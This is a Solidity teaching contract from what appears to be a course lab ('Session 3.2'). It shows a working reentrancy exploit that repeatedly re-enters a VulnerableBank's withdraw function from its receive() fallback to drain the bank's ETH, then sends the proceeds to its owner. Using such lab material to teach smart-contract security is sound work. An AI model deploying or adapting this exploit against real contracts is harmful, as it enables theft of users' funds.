// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IVulnerableBank {
    function deposit() external payable;
    function withdraw() external;
}

/// @title Attacker - Session 3.2 lab: demonstrates reentrancy against VulnerableBank
/// @notice TEACHING CONTRACT. Use ONLY against your own VulnerableBank on a LOCAL network.
contract Attacker {
    IVulnerableBank public immutable bank;
    address public immutable owner;
    uint256 public reentryCount;

    constructor(address bankAddress) {
        bank = IVulnerableBank(bankAddress);
        owner = msg.sender;
    }

    function attack() external payable {
        require(msg.sender == owner, "Only owner");
        require(msg.value > 0, "Send ETH to start");
        bank.deposit{value: msg.value}();
        bank.withdraw();
    }

    receive() external payable {
        if (address(bank).balance >= msg.value && msg.value > 0 && reentryCount < 50) {
            reentryCount++;
            bank.withdraw();
        }
    }

    function collect() external {
        require(msg.sender == owner, "Only owner");
        payable(owner).transfer(address(this).balance);
    }
}
